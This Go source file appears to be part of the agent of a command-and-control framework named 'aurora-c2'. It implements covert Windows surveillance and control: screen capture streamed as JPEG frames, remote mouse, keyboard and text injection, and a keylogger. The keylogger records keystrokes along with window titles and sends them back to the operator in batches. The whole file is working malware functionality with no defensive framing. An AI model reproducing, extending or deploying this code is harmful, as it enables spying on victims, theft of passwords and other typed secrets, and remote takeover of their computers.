package agent

import (
	"encoding/json"
	"strings"
	"time"

	"aurora-c2/agent/internal/win"
	"aurora-c2/pkg/protocol"
)

func (s *session) handleDisplayStart(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.DisplayStartArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	id := strings.TrimSpace(args.SessionID)
	if id == "" {
		return errReply("sessionId is required")
	}
	fps := args.FPS
	if fps < 1 {
		fps = 2
	}
	if fps > 10 {
		fps = 10
	}
	quality := args.Quality
	if quality < 20 {
		quality = 55
	}
	if quality > 90 {
		quality = 90
	}
	stop := make(chan struct{})
	s.displayMu.Lock()
	if old, ok := s.displays[id]; ok {
		close(old)
	}
	s.displays[id] = stop
	s.displayMu.Unlock()
	go s.displayLoop(id, stop, fps, quality)
	return okReply("display stream started", nil)
}

func (s *session) displayLoop(id string, stop <-chan struct{}, fps, quality int) {
	interval := time.Second / time.Duration(fps)
	if interval <= 0 {
		interval = time.Second
	}
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	for {
		select {
		case <-s.closed:
			return
		case <-stop:
			return
		case <-ticker.C:
			data, w, h, err := win.CaptureScreenJPEG(quality)
			if err != nil {
				continue
			}
			s.emit(protocol.EvDisplayFrame, protocol.DisplayFrame{
				SessionID: id, Width: w, Height: h, Data: data, TS: time.Now().UnixMilli(),
			})
		}
	}
}

func (s *session) handleDisplayStop(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.DisplayStopArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	s.displayMu.Lock()
	if stop, ok := s.displays[args.SessionID]; ok {
		close(stop)
		delete(s.displays, args.SessionID)
	}
	s.displayMu.Unlock()
	return okReply("display stream stopped", nil)
}

func (s *session) stopAllDisplays() {
	s.displayMu.Lock()
	defer s.displayMu.Unlock()
	for id, stop := range s.displays {
		close(stop)
		delete(s.displays, id)
	}
}

// ---------------------------------------------------------------- input

func (s *session) handleInputMouse(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.InputMouse](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.InputMouse(args.X, args.Y, args.Action, args.Button, args.Delta); err != nil {
		return errReply("mouse input: %v", err)
	}
	return okReply("", nil)
}

func (s *session) handleInputKey(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.InputKey](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.InputKey(args.VK, args.Action); err != nil {
		return errReply("key input: %v", err)
	}
	return okReply("", nil)
}

func (s *session) handleInputText(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.InputText](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	if err := win.InputText(args.Text); err != nil {
		return errReply("text input: %v", err)
	}
	return okReply("", nil)
}

// ---------------------------------------------------------------- keylog

func (s *session) handleKeylogStart(raw json.RawMessage) *reply {
	args, err := decodeArgs[protocol.KeylogStartArgs](raw)
	if err != nil {
		return errReply("invalid args: %v", err)
	}
	interval := time.Duration(args.IntervalMs) * time.Millisecond
	if interval < 200*time.Millisecond {
		interval = time.Second
	}
	if interval > 10*time.Second {
		interval = 10 * time.Second
	}
	s.keylogMu.Lock()
	if s.keylogger != nil {
		s.keylogMu.Unlock()
		return okReply("keylogger already running", nil)
	}
	kl, err := win.StartKeylogger()
	if err != nil {
		s.keylogMu.Unlock()
		return errReply("keylogger start: %v", err)
	}
	stop := make(chan struct{})
	done := make(chan struct{})
	s.keylogger = kl
	s.keylogStop = stop
	s.keylogDone = done
	s.keylogMu.Unlock()
	go s.keylogLoop(kl, stop, done, interval)
	return okReply("keylogger started", nil)
}

func (s *session) keylogLoop(kl *win.Keylogger, stop <-chan struct{}, done chan struct{}, interval time.Duration) {
	defer close(done)
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	batch := make([]protocol.KeyEvent, 0, 64)
	flush := func() {
		if len(batch) == 0 {
			return
		}
		keys := batch
		batch = make([]protocol.KeyEvent, 0, 64)
		s.emit(protocol.EvKeylog, protocol.KeylogBatch{Keys: keys})
	}
	addEvent := func(ev win.KeyEvent) {
		batch = append(batch, protocol.KeyEvent{
			VK: ev.VK, Key: ev.Key, Text: ev.Text, Window: ev.Window, TS: ev.TS,
		})
		if len(batch) >= 100 {
			flush()
		}
	}
	stopLogger := func() {
		kl.Stop()
		// The hook has been removed and its translation worker has drained its
		// raw queue. Capture anything it produced after our last select before
		// shutting down, otherwise the last keystrokes are lost.
		for {
			select {
			case ev := <-kl.Events():
				addEvent(ev)
			default:
				flush()
				return
			}
		}
	}
	for {
		select {
		case <-stop:
			stopLogger()
			return
		case <-s.closed:
			stopLogger()
			return
		case ev := <-kl.Events():
			addEvent(ev)
		case <-ticker.C:
			flush()
		}
	}
}

func (s *session) handleKeylogStop() *reply {
	s.stopKeylog()
	return okReply("keylogger stopped", nil)
}

func (s *session) stopKeylog() {
	s.keylogMu.Lock()
	stop := s.keylogStop
	done := s.keylogDone
	s.keylogStop = nil
	s.keylogDone = nil
	s.keylogger = nil
	s.keylogMu.Unlock()
	if stop == nil {
		return
	}
	close(stop)
	select {
	case <-done:
	case <-time.After(5 * time.Second):
	}
}
